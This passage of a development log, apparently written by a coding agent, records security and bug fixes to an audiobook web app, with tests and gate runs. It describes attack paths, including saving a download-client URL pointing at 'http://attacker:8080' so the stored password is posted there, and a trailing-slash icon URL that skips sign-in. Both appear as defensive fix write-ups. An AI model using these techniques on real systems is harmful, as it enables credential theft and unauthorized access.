  other than JSON `true` gets the same `400 {"error":"confirmation required"}` as before, and it is
  refused before `CONTROL.begin_delete` is called.
- The UI JS needed no change. `abDelete` already sends `confirm: true`, and so does
  `docs/verify-page.py`. No test sent a non-boolean confirm for a delete (checked by grep). No doc
  describes the delete body's `confirm`, so there was no doc change.

**Test.** `tests/test_delete_revision.py`, new test
`test_only_the_json_value_true_confirms_a_delete`. It sends 8 values (`"false"`, `"true"`, `"0"`,
`"no"`, `1`, `[1]`, `{"x": 1}`, `1.0`) with no revision. Each one must get a 400 `confirmation required`,
the row, the source file and the published file must all survive, and no delete claim may be held.

It fails before the fix: all 8 subtests failed. The first one actually deleted the book:

```
FAIL: ... test_only_the_json_value_true_confirms_a_delete ... (confirm='false')
AssertionError: 200 != 400 : {'ok': True, 'deleted': 'Author/Book', 'source_removed': True, 'source_kind': 'folder', 'source_kept': False, 'source_kept_reason': '', 'output': 'removed', 'output_kept_reason': ''}
...
Ran 8 tests in 4.004s
FAILED (failures=8)
```

After the fix, `python3 -m unittest tests.test_delete_revision tests.test_p0_delete tests.test_delete_safety
tests.test_delete_errors tests.test_claim_race_prod -q` ran 49 tests, `OK`.

**Gate** (after `d0be657`, runner `/tmp/gate_2026-12-26-web-5.py`, output tails verbatim):

```
===== suite (rc=0, 1368s)
$ python3 -m unittest discover -s tests -q
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 5015 tests in 1365.665s

OK

===== verify-page (rc=0, 2s)
$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

===== ruff (rc=0, 0s)
$ ~/.hermes/home/.local/bin/ruff check --select E9,F63,F7,F82 .
All checks passed!
```

That is 5015 tests, one more than web-4's 5014, which is the new test. `ruff` is not on PATH in this
sandbox, so the runner calls the binary by its full path. This pass did not touch matching, tiering or
unit selection, so matchbench was not required and was not run.

**Needs decision (owner)**
- **Should a delete require the revision?** The `revision` field is still optional. A body with
  `"confirm": true` and no `revision` deletes without the preflight check (`web.py:14898`,
  `if shown is not None`). The UI always sends one. Making it required would refuse any script or API
  client that deletes without calling `/api/delete-preflight` first. That changes the API contract, so
  it is left for the owner. This pass only closes the non-boolean confirm hole the brief asked for.

Not done: no version bump, no CHANGELOG entry, no tag, push, merge, docker build, restart or deploy.

---

## 2026-12-26-web-4 — HIGH BUG — A malformed metadata save erases existing corrections and locks

Target `pass/wq-2026-12-26-web-4` in `/opt/data/wt-wq-2026-12-26-web-4`, base `40919fb`, fix commit
`f43ff51`. Source `review-2026-12-26-web-2a6c08f.md`. The brief's `web.py` lines had moved: at HEAD the
`set_meta` handler is at `web.py:14675-14676`. The `overrides.py:32-39` (`normalise`) and
`state.py:1303-1314` (`set_overrides` / `save_overrides`) citations resolve as stated.

**Root cause.** `set_meta` did `overrides_mod.normalise(payload.get("fields") or {})`. `normalise()`
returns `{}` for anything that is not a dict, and it silently drops unknown keys. `save_overrides()` then
stores exactly that dict as the whole correction set, and it unlocks every field in `before - custom`.
So a body with no `fields`, `fields: []`, `fields: "..."`, `fields: {}` or `{"titel": ...}` answered
`200 ok` while erasing every correction and lock. The next conversion would retag the book from the
catalog. A non-text value was stored as its Python repr: `{"title": {"x": 1}}` saved the title `"{'x': 1}"`.

**What changed**
- `audiobind/overrides.py`: new `parse_submission(raw) -> (clean | None, reason)`. It refuses a `fields`
  that is not an object or names none of `FIELDS`. It also refuses a known field whose value is not text
  (`str` or `null`; `authors` may also be a list of strings). Otherwise it returns `normalise(raw)`. An
  explicit `""` (or `null`) still clears that one field, which is how the editor hands a field back.
- `audiobind/web.py` (`set_meta`): validates through `parse_submission()` and answers
  `400 {"error": "... nothing was changed."}` before taking the writer claim or writing anything.
- No change to `state.py`, the UI JS (`abSaveMeta` always sends all five boxes as strings) or any doc. No
  doc describes this API body.

**Tests.** `tests/test_overrides.py`, `TestConcurrentMetadataSaves`, two new tests:
- `test_a_malformed_save_keeps_the_stored_corrections_and_locks`: 10 bodies (no `fields`, `null`, `[]`, a
  list, a string, `{}`, unknown-only keys, a dict title, a list narrator, non-string authors). Each must be
  a 400, and the stored overrides and locked fields must be unchanged.
- `test_well_formed_saves_still_clear_and_set`: the editor's shape (all five boxes, emptied and `null`
  boxes clear their field and unlock it) and an `authors` list still save with 200.

Fails before. Both tests were run against HEAD-before-fix source (a `git archive` copy with only the new
test file, runner `/tmp/wq-2026-12-26-web-4_before.py`). All 10 malformed subtests fail, for example:

```
FAIL: ... (body={'action': 'set_meta', 'path': 'Lewis/Moneyball'})
AssertionError: 200 != 400 : {'ok': True, 'unit': 'Lewis/Moneyball', 'custom': [], 'locked': [], ...}
FAIL: ... (body={... 'fields': {'title': {'x': 1}}})
AssertionError: 200 != 400 : {'ok': True, ... 'locked': ['title'], 'overrides': {'title': "{'x': 1}", ...}}
Ran 2 tests in 1.087s
FAILED (failures=10)
```

The well-formed test passes at base too, so the fix does not change the editor's own behaviour.
After the fix, `python3 -m unittest tests.test_overrides -q` ran 33 tests, `OK`.

**Gate** (after `f43ff51`, runner `/tmp/wq-2026-12-26-web-4_gate.py`, output tails verbatim):

```
===== python3 -m unittest discover -s tests -q (exit 0)
  _warnings.warn(self.warn_message, ResourceWarning)
wishlist watcher: the tracker could not be reached (AssertionError); backing off 60s
----------------------------------------------------------------------
Ran 5014 tests in 1335.722s

OK
===== VERIFY_PORT=18099 python3 docs/verify-page.py (exit 0)

FAILURES: none
ALLOWED_HOSTS is not set: the web UI answers to this machine ... (stderr, printed after stdout by the runner)
watcher test (tracker) failed: AssertionError                    (stderr, an expected-failure fixture)
===== ruff check --select E9,F63,F7,F82 . (exit 0)
All checks passed!
```

`FAILURES: none` is the last line of verify-page's stdout. The runner appends stderr after stdout, so the
two stderr lines come after it. Ruff statistics, base `40919fb` vs `f43ff51` (`/tmp/wq-2026-12-26-web-4_len.py`):
`1045 E501 / Found 1137 errors` on both, so no new findings. The longest added line is 107 characters.
`tests.matchbench` was not run: no matching, tiering or unit-selection code changed.

**Needs decision (owner)**
1. **A partial but well-formed save still replaces the full set.** `{"fields": {"title": "X"}}` stores
   only the title. It clears and unlocks a stored narrator/series the body did not mention, because
   `save_overrides()` treats the body as the complete correction set. The editor always sends all five
   boxes, so the UI is not affected. Existing tests rely on these replace semantics (e.g.
   `test_save_overrides_locks_unlocks_and_refuses_a_missing_row`). Deciding whether an omitted known
   field should mean "keep" (merge) is your call. It is not changed here.
2. **Unknown keys next to known ones are ignored, not refused.** `{"title": "X", "titel": "Y"}` saves the
   title. The brief asked only for unknown-only bodies to be refused. Refusing any unknown key is a
   one-line change in `parse_submission()` if you want it.
3. **Numbers are refused now.** `{"series_index": 3}` used to save `"3"` and is now a 400 ("must be
   text"). No caller in the repo sends one. Say if API clients should be allowed numbers for
   `series_index`.

Nothing was pushed, tagged, bumped or deployed.


## 2026-12-26-web-3 — HIGH SECURITY — Concurrent settings saves can defeat tracker and Audiobookshelf secret binding

Target `pass/wq-2026-12-26-web-3` in `/opt/data/wt-wq-2026-12-26-web-3`, base `7eeaf2f`, fix commit
`22f2237`. Source `review-2026-12-26-web-2a6c08f.md`. The brief's lines had moved by HEAD. The cited code
is at `web.py:15503-15508` (Save: `set_effective` → `session_binding_write(validated)` → `set_meta_many`),
plus the same shape at `:15390-15396` (reset to container), `:15815` (tracker preset) and
`wizard.py:239-242` (loopback save). The `return secret` on a fingerprint mismatch was at `config.py:1204-1205`.

**Root cause.** `session_binding_write()` read `before = _EFFECTIVE`, the map published by the last
`set_effective()`, outside any lock. `set_meta_many()` took `State._lock` and `BEGIN IMMEDIATE` only
afterwards. Reproduced interleaving: the tracker session is the container's and was never bound. Save 1
(`tracker_url` → B) computes `{origin: A, fp: fp(old)}`. Save 2 stores a fresh session with
`{origin: A, fp: fp(fresh)}` and commits. Save 1 then commits url B with the binding for the OLD session.
`_bound_secret()` saw `fp != fp(fresh)` and returned the fresh session, which went to host B.

**What changed**
- `audiobind/state.py`: new `State.meta_transaction()`. It holds the lock and one `BEGIN IMMEDIATE` around
  a read-then-write, so no other thread or process can commit a meta row between the reads and the write.
  `set_meta_many()` inside it joins that transaction (it checks `connection.in_transaction`: autocommit plus
  the held RLock mean the open transaction belongs to this thread). The row write moved to `_put_meta()`.
- `audiobind/config.py`: new `save_settings(state, written, follow=())`. It reads the settings and
  binding rows inside `meta_transaction()` (`_stored_effective()`, split out of `set_effective()`). It
  computes the binding rows from that snapshot (`session_binding_write(..., before=)`) and writes them with
  the settings. `_bound_secret()` now returns `""` when the stored fingerprint disagrees with the secret.
  `_binding_write()` leaves an existing binding alone when the write does not carry the secret, so it no
  longer rebinds a mismatched secret to "where it has been going".
- `audiobind/web.py` (Save, reset to container, tracker preset) and `audiobind/wizard.py` (loopback save)
  all call `save_settings()`. The `set_meta_many` call each one makes is unchanged: one batch, the same
  rows. So the existing single-write tests (`test_watcher_gui_settings`, `test_wizard_preset`,
  `test_definitions`) still hold.
- `docs/known-issues.md`: new entry "Two saves at once could pair a new secret with an old binding".

**Tests.** New `tests/test_settings_binding_snapshot.py`, 4 tests:
- `test_a_session_saved_mid_way_through_an_address_save_is_not_sent_to_the_new_host`: a real
  `/api/settings` Save of `tracker_url` alone, with the container's never-bound session. A hook on
  `watcher.tracker_effective_values` commits the other request's fresh session and its binding for the
  original host. That point is after the Save read the published settings and before it writes. The test
  asserts the stored binding is the fresh session's, that the tracker client sends no Cookie to the new
  host, and that `secret_withheld()` is true. Moving back to the original host sends the fresh session.
- `test_the_binding_is_computed_while_the_write_holds_the_database`: while the binding is computed, a
  second thread's `set_meta_many` is still blocked after 0.3 s, and the connection is in a transaction.
- `test_a_secret_that_is_not_the_bound_one_is_withheld_even_at_the_bound_address`: covers all six bound
  secrets (`tracker_session`, `abs_token`, the four client passwords).
- `test_a_write_that_does_not_carry_the_secret_never_rebinds_a_mismatched_one`: all six.

Fails before. The new file was run against base `7eeaf2f` (a `git archive` copy, runner
`/tmp/wq-2026-12-26-web-3_failbefore.py`):

```
FAIL:  test_a_session_saved_mid_way_through_an_address_save_is_not_sent_to_the_new_host
       AssertionError: {'ori[39 chars]p': 'dbb838ee…'} != {'ori[39 chars]p': '163f427d…'}   (binding of the OLD session)
FAIL:  test_a_secret_that_is_not_the_bound_one_is_withheld_even_at_the_bound_address  x6 keys
       AssertionError: 'S-TWO' != ''
ERROR: test_a_write_that_does_not_carry_the_secret_never_rebinds_a_mismatched_one  x6 (no before= at base)
ERROR: test_the_binding_is_computed_while_the_write_holds_the_database (no config.save_settings at base)
Ran 4 tests in 2.130s
FAILED (failures=7, errors=7)
```

After the fix: `Ran 4 tests … OK`. The binding and settings modules were run before the commit:
`test_session_origin_binding test_abs_token_binding test_client_pass_binding test_watcher_gui_settings
test_wizard_preset test_definitions test_setup_checks`: `Ran 218 tests in 91.072s  OK`. The
`OSError: disk full` traceback in that output is the server log of the existing
`test_a_failed_store_leaves_nothing_behind`, which still passes. It now raises inside
`meta_transaction()`, which rolls back.

Lint: `ruff check --statistics tests/test_settings_binding_snapshot.py` is clean. No added line is over 110
characters. The 14 E501 and 1 I001 in `audiobind/config.py` were there before.

**Gate** (after commit `22f2237`, runner `/tmp/wq-2026-12-26-web-3_gate.py`, log
`/tmp/wq-2026-12-26-web-3_gate.log`). `VERIFY_PORT=18099` was set in the runner's environment. The ruff
step runs `~/.hermes/home/.local/bin/ruff check --select E9,F63,F7,F82 .` (ruff is not on PATH here).

```
===== suite
$ python3 -m unittest discover -s tests -q
----------------------------------------------------------------------
Ran 5012 tests in 1348.260s

OK
--- exit 0 in 1350s

===== verify-page
$ python3 docs/verify-page.py
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
--- exit 0 in 2s

===== ruff
$ ruff check --select E9,F63,F7,F82 .
ruff 0.17.4
All checks passed!
--- exit 0
```

The suite's stderr tail holds the usual expected log lines (wishlist watcher, `watcher test (…) failed`,
ResourceWarnings from tests that raise HTTPError). None is a failure. The count is 5012, the previous
pass's 5008 plus the 4 new tests.

Matchbench was not run. Nothing in matching, tiering or unit selection changed.

**Needs decision (owner)**
- **A container secret changed after it was bound is now withheld.** Example: the owner rotates
  `TRACKER_SESSION` (or `ABS_TOKEN`, or a client password) in the container template while a binding row
  for the old value exists. Before this fix the new value was sent wherever the address pointed. Now
  `_bound_secret()` withholds it, `secret_withheld()` is true, and the page shows it as not set. It is
  usable again once it is typed on the page or its setting is reset to the container value, which
  rebinds it to the current address. Withholding is the safe default the brief asks for. The other way
  would trust a mismatch when both the secret and the address come from the container (no saved
  override): a web request cannot write those, so they are the owner's own configuration. That trades
  some safety for convenience, and the choice is the owner's. I did not check whether the page shows
  "Reset to container value" for a setting that has no saved override. The `reset_keys` API accepts it
  either way.
- `session_binding_write()` is still public. The `before=` it now takes defaults to the published map,
  for callers that only compute rows. Every write in the repo goes through `save_settings()`. A future
  write path that called `session_binding_write()` and then `set_meta_many()` itself would bring the race
  back. The `known-issues.md` rule says so, but nothing enforces it.

Nothing was pushed, tagged, merged, deployed or restarted. There was no version bump. No live config
or library data was touched.

## 2026-12-26-web-2 — HIGH SECURITY — A write credential can redirect stored download-client passwords

Target `pass/wq-2026-12-26-web-2` in `/opt/data/wt-wq-2026-12-26-web-2`, base `6ec07e6`, fix commit
`15e6075`. Source `review-2026-12-26-web-2a6c08f.md`. Cited code confirmed at base: `ROUTE_SCOPES` gives
`/api/settings` and every `WATCHER_TEST_ROUTES` entry to `write` (`web.py:11089`, `:11108`).
`watcher.make_qbit()` built `QbitClient(qbit_url(), _setting("qbit_user"), _setting("qbit_pass"))`, and
`QbitClient.login()` posts `username`/`password` to `self.url + "/api/v2/auth/login"`. A write key could save
`{"qbit_url": "http://attacker:8080"}` alone, because a blank secret box keeps the stored one. A POST to
`/api/watcher/test-qbit` then sent the owner's password there. Deluge, Transmission and rTorrent
(`make_client()`) had the same shape.

**Root cause.** The repo already had a rule for this: `config._SECRET_BINDINGS` sends a secret only to the
address it was saved with. The tracker session (2026-12-20-core-2) and the ABS token (2026-12-24-support-3)
used it. The four download-client passwords were never added.

**What changed**
- `audiobind/config.py`: `qbit_pass`, `deluge_pass`, `transmission_pass` and `rtorrent_pass` join
  `_SECRET_BINDINGS` (new `CLIENT_PASS_BINDINGS`). Each is bound to its own client URL. The binding is a
  meta row `<secret>_binding` = `{"origin", "fp"}`, written in the same transaction as the setting by the
  existing `session_binding_write`. Every write path already calls that: Save, reset-to-container, and the
  preset. A new `client_address()` compares addresses by scheme, host, port and path (via `abs_address`),
  and as `scgi://host:port` for rTorrent SCGI. A password whose address moved is withheld (`""`) by
  every effective getter, so the page shows "not set" and nothing sends it. Typing it again binds it to
  the new address, and moving back uses it again. New `secret_withheld(key)`.
- `audiobind/watcher.py`: `make_qbit()` and `make_client()` read address, user and password from one
  published snapshot (`effective_values`). A Save landing between two reads can no longer pair a new
  address with the old password. `probe_qbit_report()` answers "The saved <client> password was entered for a
  different address. Type the password again…" (`kind: auth`) and sends nothing, not even the user name.
- `audiobind/wizard.py`: the setup guide's loopback retry saves `127.0.0.1:<same port>` itself. It now writes
  the URL and the binding in one transaction (`session_binding_write(..., follow=("qbit_pass",))`), so the
  password moves with an address the server chose. It moves only if it was deliverable before (a
  withheld password never follows). Without this the guide's own save would have locked the owner out.
- Docs: `docs/configuration.md` (download-client section) and `docs/known-issues.md`.

**Tests.** New `tests/test_client_pass_binding.py`, 17 tests. They go through the live server with a real
`write` API credential (`ApiKeyCase`), and `QbitClient._post` is patched to record every URL and form.
- `test_the_saved_password_is_not_posted_to_the_new_host`: the owner saves URL and password, and Test
  posts the password to OLD. A write key then saves `qbit_url=EVIL` with a blank box. The stored value
  is unchanged, Test answers "different address", and **zero requests** go out.
- The watcher-cycle client, a container (env) password, re-typing, moving back, the same address spelled
  differently, another port/scheme/path, reset to the container URL, and the page's "not set".
- Deluge, Transmission and rTorrent SCGI are each withheld after an address move. Moving one client
  leaves the others bound.
- Loopback: the guide's saved `127.0.0.1` address keeps the password, and a withheld password does not
  follow.
- One snapshot: `make_qbit` does not read field by field.
- `tests/test_watcher.py::TestOffSwitch::test_settings_come_through_the_effective_config_getter`
  patched only `effective_val`. It now also patches `effective_values` and asserts the qBittorrent fields
  are read through it (see the gate history).

Fails before. The new file was run against base `6ec07e6` (a `git archive` copy, runner
`/tmp/wq-2026-12-26-web-2_base_run.py`):

```
FAIL: test_a_container_password_is_not_sent_to_an_address_saved_on_the_page
FAIL: test_a_reset_to_the_container_address_withholds_it_too
FAIL: test_another_port_or_scheme_is_another_address
FAIL: test_the_saved_password_is_not_posted_to_the_new_host
FAIL: test_the_settings_page_says_not_set_rather_than_set
FAIL: test_the_watcher_cycle_client_does_not_carry_it_either
FAIL: test_address_and_password_come_from_the_same_published_map
FAIL: test_deluge
FAIL: test_rtorrent_scgi
FAIL: test_transmission
ERROR: test_shapes                                  (no config.client_address at base)
ERROR: test_a_withheld_password_does_not_follow     (no follow= at base)
Ran 17 tests in 9.115s
FAILED (failures=10, errors=2)
```

The 5 that pass at base guard behaviour that must not change: re-typing, moving back, the same address
spelled differently, one client's move leaving the others alone, and the loopback keeping the password.
With the fix, the 19 neighbouring files (ABS and session binding, every client, settings, wizard steps
1-4, preset, p6 API keys) plus the new one gave `Ran 368 tests in 146.014s OK`.

**Gate** on `15e6075` (runner `/tmp/wq-2026-12-26-web-2_gate.py`, log `/tmp/wq-2026-12-26-web-2_gate.log`):

```
HEAD 15e6075

$ python3 -m unittest discover -s tests -q
Ran 5008 tests in 1349.062s

OK
===== exit 0 in 1351s

$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none
===== exit 0 in 2s

$ ruff check --select E9,F63,F7,F82 .   # /home/hermes/.hermes/home/.local/bin/ruff
All checks passed!
===== exit 0 in 0s
```

ruff `--statistics`, base `6ec07e6` vs `15e6075`: E501 1045 → 1045, F401 20 → 19 (`watcher._config` is now
used), total 1138 → 1137. No invalid-syntax findings. No new finding of any code.

Gate history, as it happened:
- The first full gate, on the pre-amend commit `dafc4ae`, was **red**: `Ran 5008 tests in 1338.885s`,
  `FAILED (errors=1)`. The error was
  `test_watcher.TestOffSwitch.test_settings_come_through_the_effective_config_getter`:
  `QbitError: QBIT_URL is not an http(s) URL: ''`. That test patches `watcher.effective_val` alone, and
  `make_qbit` now reads through `effective_values` (the one-snapshot read, on purpose). So the patched
  values never reached it. verify-page and ruff were green on that run.
- I updated the test to patch both getters (its intent, "settings come through the effective
  getters", is kept and tightened). The first amend added one E501 in that test, which I split, and the
  second amend gave `15e6075`. The gate above is the full rerun on `15e6075`, green.
- Before committing, a ruff count found 3 lines over 110 characters that I had added. I wrapped them,
  with no change in behaviour.

**Needs decision (owner)**
1. **A password with no address yet binds to the first address saved, by whoever saves it.** This is the
   existing `_SECRET_BINDINGS` rule ("set before any URL, to the first one"), kept for the tracker and ABS
   too. If `QBIT_PASS` comes from the container while `QBIT_URL` is empty, a write key could still save the
   first address. Making that stricter (a fresh password, or owner-only, for the first address) changes the
   setup flow for container-configured installs, so I left it as it is.
2. **A write key can still re-point the download client with its own password.** The binding stops the
   *saved* password from leaking. But `/api/settings` is `write`, so a key can save `qbit_url` + `qbit_user`
   + `qbit_pass` of a server it controls. The watcher would then upload private-tracker `.torrent` files
   (whose announce URLs usually carry the passkey) to that server, and the tracker URL could be moved
   the same way. Making the connection settings (client URLs and logins, tracker fields) `OWNER`-only
   for API credentials would close it, like `ABS_TEST_ROUTE` (audiobind-F14). That changes what a
   `write` key may do, so it is your call.
3. The client user names are not bound: they are not secrets, and moving the address withholds the
   password, which is the part that matters.

Nothing was pushed, tagged, merged, released or deployed. No version bump, no docker, no live config.

## 2026-12-26-web-1 — HIGH SECURITY — A trailing slash on a public icon URL bypasses sign-in

Target `pass/wq-2026-12-26-web-1` in `/opt/data/wt-wq-2026-12-26-web-1`, base `f5349b8`, fix commit
`aa4f270`. Source `review-2026-12-26-web-2a6c08f.md`. I confirmed the cited code at HEAD:
`_auth_status` exempts `path.rstrip("/")` against `AUTH_EXEMPT`/`SETUP_EXEMPT` (`web.py:13758-13762`).
But `do_GET` matched the icon on the raw path, `if path in ("/favicon.svg", "/icon.svg")`
(`web.py:14167`). So `/favicon.svg/?status=all` got through without sign-in, missed the icon
handler, and fell through to `render(self.state, ...)`, the full library page.

**Root cause.** Authorization and dispatch used two different spellings of the path. Also, nothing
stopped an exempt path that no handler answered from reaching the library page.

**What changed** (`audiobind/web.py`, `do_GET` only):
- The icon route matches `path.rstrip("/")`, the same normalized path auth exempted. `/favicon.svg/`
  and `/icon.svg//` now serve the icon (or `404 no icon`), with or without sign-in.
- Defence in depth: just before the library-page fallback, a path whose normalized form is in
  `SETUP_EXEMPT` (a superset of `AUTH_EXEMPT` plus `/setup` and `/healthz`) answers `404 not found`
  as text/plain. A public route added later without a handler cannot serve library data. HEAD goes
  through `do_GET`, so it is covered too.
- I checked the other exempt routes for the same mismatch and found none. `/login` and `/setup`
  are dispatched on `rstrip("/")`. GET `/logout` gets 405 from `_refuse_get_on_post_only`, which
  also strips. `/healthz` is dispatched by `startswith`. `do_POST` normalizes once and uses that for
  both auth and dispatch, and ends in a JSON 404.

**Tests (red before, green after).** In `tests/test_auth.py`, `AuthLiveTests`, 3 new tests on a live
server holding a library unit `Author/Book`:
- `test_trailing_slash_on_icon_never_serves_the_library`: signed out with auth on, GET and HEAD of
  `/favicon.svg/?status=all`, `/icon.svg/`, `/favicon.svg//` and `/icon.svg/?view=list`. Each must
  be 200 or 404, not text/html, with no `<html` and no `Author/Book` in the body.
- `test_trailing_slash_on_icon_never_serves_the_library_before_setup`: the same checks with no
  account and no token (the setup-pending exemptions).
- `test_unhandled_public_path_is_404_not_the_library`: patches a handler-less `/public-probe` into
  both exempt lists, and asserts GET `/public-probe/?status=all` is 404 with no library data.

Run against `f5349b8`'s code (a `git archive HEAD` copy with only the new `tests/test_auth.py` added;
runner `/tmp/wq_2026_12_26_web_1_failbefore.py`):

```
FAIL: test_trailing_slash_on_icon_never_serves_the_library
AssertionError: 'text/html' unexpectedly found in 'text/html; charset=utf-8' : /favicon.svg/?status=all
FAIL: test_trailing_slash_on_icon_never_serves_the_library_before_setup
AssertionError: 'text/html' unexpectedly found in 'text/html; charset=utf-8' : /favicon.svg/?status=all
FAIL: test_unhandled_public_path_is_404_not_the_library
AssertionError: 200 != 404
Ran 3 tests in 1.624s
FAILED (failures=3)
```

With the fix: `python3 -m unittest tests.test_auth tests.test_favicon tests.test_account_web -q` →
`Ran 121 tests in 56.512s OK`.

**Gate** on `aa4f270` (runner `/tmp/wq_2026_12_26_web_1_gate.py`, log `/tmp/wq-2026-12-26-web-1-gate.txt`):

```
HEAD aa4f270

$ python3 -m unittest discover -s tests -q
exit 0 (1347s)
Ran 4991 tests in 1344.186s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
exit 0 (2s)
  ok   asset wizard.9a3388f959a3eaaa.js: 200, immutable year cache, Vary, type
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .   # /home/hermes/.hermes/home/.local/bin/ruff, HEAD aa4f270
exit 0
All checks passed!
```

Gate history, as it happened:
- The first gate run, on the pre-amend commit `89198fa`, was stopped about 2 minutes in, before any
  results. One added docstring was 112 characters, over the 110 limit. I shortened it (no change
  in behaviour) and amended to `aa4f270`.
- The `aa4f270` run passed the suite and verify-page. Then the runner crashed on its ruff step: it
  built a doubled `~/.hermes/home/.hermes/home/.local/bin/ruff` path (FileNotFoundError), so ruff
  never ran. I ran that step alone on the same `aa4f270` with
  `/tmp/wq_2026_12_26_web_1_ruff.py`, which is the ruff block above.

The stderr lines "watcher test (…) failed" and "the tracker could not be reached" are stubbed
failures that those tests trigger on purpose. No added line is over 110 characters (the longest is
109). I did not run `tests.matchbench`: only HTTP routing changed, nothing in matching, tiering or
unit selection.

**Needs decision (owner):**
- The new fallback returns a plain-text `404 not found` for an exempt path that no handler answered.
  If you want one 404 body format across the server (HTML for pages, JSON for `/api`), that is a
  separate choice. I did not pick one.
- Other GET routes still match on the raw path (`startswith("/cover")`, `startswith("/api/units")`,
  `startswith("/settings")`, `path in ("/series", "/series/")`). None of them is exempt, so all of
  them still require sign-in and none can bypass it. Moving every dispatch to one normalized path
  would be a wider refactor than this finding needs.

## 2026-12-25-ux-5 — HIGH UX — Convert can ignore the ASIN the operator just pasted

Target `pass/wq-2026-12-25-ux-5` in `/opt/data/wt-wq-2026-12-25-ux-5`, base `72d1b09`, fix commit
`fe16a77`. Source `review-2026-12-25-ux-d9fa97c.md`. I confirmed the cited text at HEAD. The
narrator-conflict advice is at `advice.py:387-399`, and the Convert click is in `abUnitAction` at
`web.py:1892-1898`. The `web.py:1861-1875` lines are `abSettleUnit`, the poll that runs after it.

**Root cause.** The ASIN box in the book window is read only by **Choose the exact Audible
edition** (`set_asin`), which saves the override. **Convert** posts `{action: 'force', path}` and
nothing else, so it encodes with the edition already saved. The advice said "paste its ASIN, then
press Convert" in six places: the narrator conflict, no catalog match, the generic hold, NONE,
COLLECTION and LOW. Following it converted the book with the previous match. The confirmation named
the book but not the edition, so there was no chance to notice.

**What changed.**
- `web.py` JS: new `abAsinPending(scope)` compares the box with the saved ASIN (`data-saved-asin`),
  ignoring spaces and case. New `abAsinTyped` runs on `input` in the box. While an ASIN is pending,
  it turns off every `button[data-force]` in the window, and their tooltip names the ASIN and says
  to apply it first. If **Convert** is pressed with one pending anyway, nothing is sent: a toast
  says to press Choose the exact Audible edition, which gets the focus.
- `web.py` confirmation: it reads "Convert “Title” anyway with the Audible edition B0… (“Match
  title”, read by Narrator)?". The label comes from new `edition_label(unit, data)`. It shows the
  saved ASIN, plus a title and narrator only when the recorded match is for that same ASIN, so it
  never borrows another edition's details. The book window's Convert and the row **⋮** menu's
  Convert both carry `data-edition`.
- `advice.py`: the six lines now say to paste the ASIN and press **Choose the exact Audible
  edition**. "Press Convert to keep {asin}" and the other press-Convert options for the existing
  match are unchanged.
- `docs/using.md`: the Match tab bullet says a pasted ASIN takes effect only through Choose the
  exact Audible edition, that Convert is off while one is pending, and that the confirmation names
  the edition. The Not on Audible paragraph adds the Choose step.

**Tests (red before, green after).** New `tests/test_ux5_convert_uses_saved_edition.py`, 10 tests:
- 4 node-harness tests run the real `abAsinPending`, `abAsinTyped` and `abUnitAction`:
  - an unapplied ASIN sends nothing, shows no confirmation, shows the toast and focuses Choose;
  - typing turns Convert off, and typing the saved ASIN back (case and spaces aside) turns it on
    again with its old tooltip;
  - the confirmation names the edition and posts the same `force` body as before;
  - the row menu (no ASIN box) still confirms and names the edition.
- 3 test `edition_label`, 2 test the rendered book window and kebab markup, and 1 checks that none
  of the five advice cases says "ASIN … then press Convert".

With the new test on `72d1b09`'s `audiobind/` (`git checkout HEAD~1 -- audiobind`, then restored):
`Ran 10 tests ... FAILED (failures=6, errors=8)`. With the fix, it passes together with
`test_ux4_no_catalog_convert`, `test_narrator_hold_advice`, `test_advice`, `test_advice_short_reason`
and `test_f09_queued_toast`: `Ran 58 tests ... OK`.

**Gate** (runner `/tmp/wq-2026-12-25-ux-5-gate.py`, log `/tmp/wq-2026-12-25-ux-5-gate.log`):

```
HEAD fe16a77

$ python3 -m unittest discover -s tests -q
Ran 4988 tests in 1318.291s

OK

$ VERIFY_PORT=18099 python3 docs/verify-page.py
  ok   stylesheet: gzip variant is the stored one, carries Vary and decompresses to the source

FAILURES: none

$ ruff check --select E9,F63,F7,F82 .               # ruff from ~/.local/bin (not on PATH)
All checks passed!
```

The first gate run (on `5c763ef`) was red: `Ran 4988 tests ... FAILED (failures=1)`. The failure
was `test_advice_names_real_buttons.test_every_press_names_a_real_button`. It allows "press X" only
for labels in `BOOK_BUTTONS`, and that list had no "Choose the exact Audible edition", because the
old copy said "Open Choose…", never "press". The button is real: the ASIN row's
`>Choose the exact Audible edition</button>`. I added it to `BOOK_BUTTONS`, asserted its
`</button>` exists in `test_the_labels_exist_on_the_page`, and amended the fix commit to
`fe16a77`. The run above is the rerun on `fe16a77`.

The stderr lines "watcher test (…) failed" in the suite and verify-page are stubbed failures that
those tests trigger on purpose (as in ux-4). `ruff check` on `advice.py` and the new test is clean.
No line added to `web.py` is longer than 110. I did not run `tests.matchbench`: only UI behaviour
and copy changed, nothing in matching, tiering or unit selection.

**Needs decision (owner):**
- The server does not check anything for `force`. A stale page (another tab saved a different ASIN)
  would still name the ASIN it was rendered with. One option is for Convert to send the edition it
  names, and for the server to refuse when the saved ASIN differs. That changes the API, so I left
  it for you.
- On a Not on Audible book (no saved ASIN), the confirmation has no edition to name. It keeps the
  ux-4 line "A book with no Audible entry is not converted - paste its ASIN first".

## 2026-12-25-ux-4 — HIGH UX — Convert promises a folder-name fallback that cannot run

Target `pass/wq-2026-12-25-ux-4` in `/opt/data/wt-wq-2026-12-25-ux-4`, base `8ea29a6`, fix commit
`757c9b5`. Source `review-2026-12-25-ux-d9fa97c.md`. I confirmed the cited text at HEAD.
`advice.py:453-457` matched. The other cited lines had moved: the forced branch is now at
`pipeline.py:1830` (`elif force and audit.match.product:`), the Convert confirm is at
`web.py:1892-1897`, and the same promise is also in `GROUP_REASONS["not_on_audible"]`
(`advice.py:104-107`).

**Root cause.** Convert anyway converts only when the audit has a catalog product. An empty
Audible search returns a `Match()` with no product (confidence NONE), so a forced check of that book
skips the forced branch and ends in `rec("review")`. The row's status and note stay the same. But
